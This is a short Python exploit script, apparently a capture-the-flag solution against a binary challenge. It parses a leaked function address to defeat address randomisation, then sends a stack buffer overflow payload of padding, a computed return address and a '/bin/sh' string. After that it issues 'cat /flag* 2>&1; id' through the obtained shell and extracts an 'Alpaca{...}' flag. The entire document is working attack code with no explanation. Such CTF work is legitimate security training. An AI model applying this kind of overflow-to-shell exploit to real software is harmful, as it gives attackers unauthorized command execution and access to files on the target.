import os,sys,time,select,re,struct
buf=b''
def rd(t):
    global buf
    end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([0],[],[],0.2)
        if r:
            c=os.read(0,65536)
            if not c: return
            buf+=c
while b'input >' not in buf:
    c=os.read(0,4096)
    if not c: break
    buf+=c
win=int(re.search(rb'win function: (0x[0-9a-f]+)',buf).group(1),16); base=win-0x1280
p=b'A'*72+struct.pack('<Q',base+0x12be)+b'B'*8+b'/bin/sh\x00'
if b'\n' in p: sys.stderr.write('newline in payload\n'); sys.exit(2)
os.write(1,p+b'\n'); rd(1.5)
os.write(1,b'cat /flag* 2>&1; id\n'); rd(3)
s=buf.decode(errors='replace'); sys.stderr.write(s[-500:]+'\n')
f=re.findall(r'Alpaca\{[^}\n]*\}',s)
if f: sys.stderr.write('RESULT:'+f[0]+'\n')
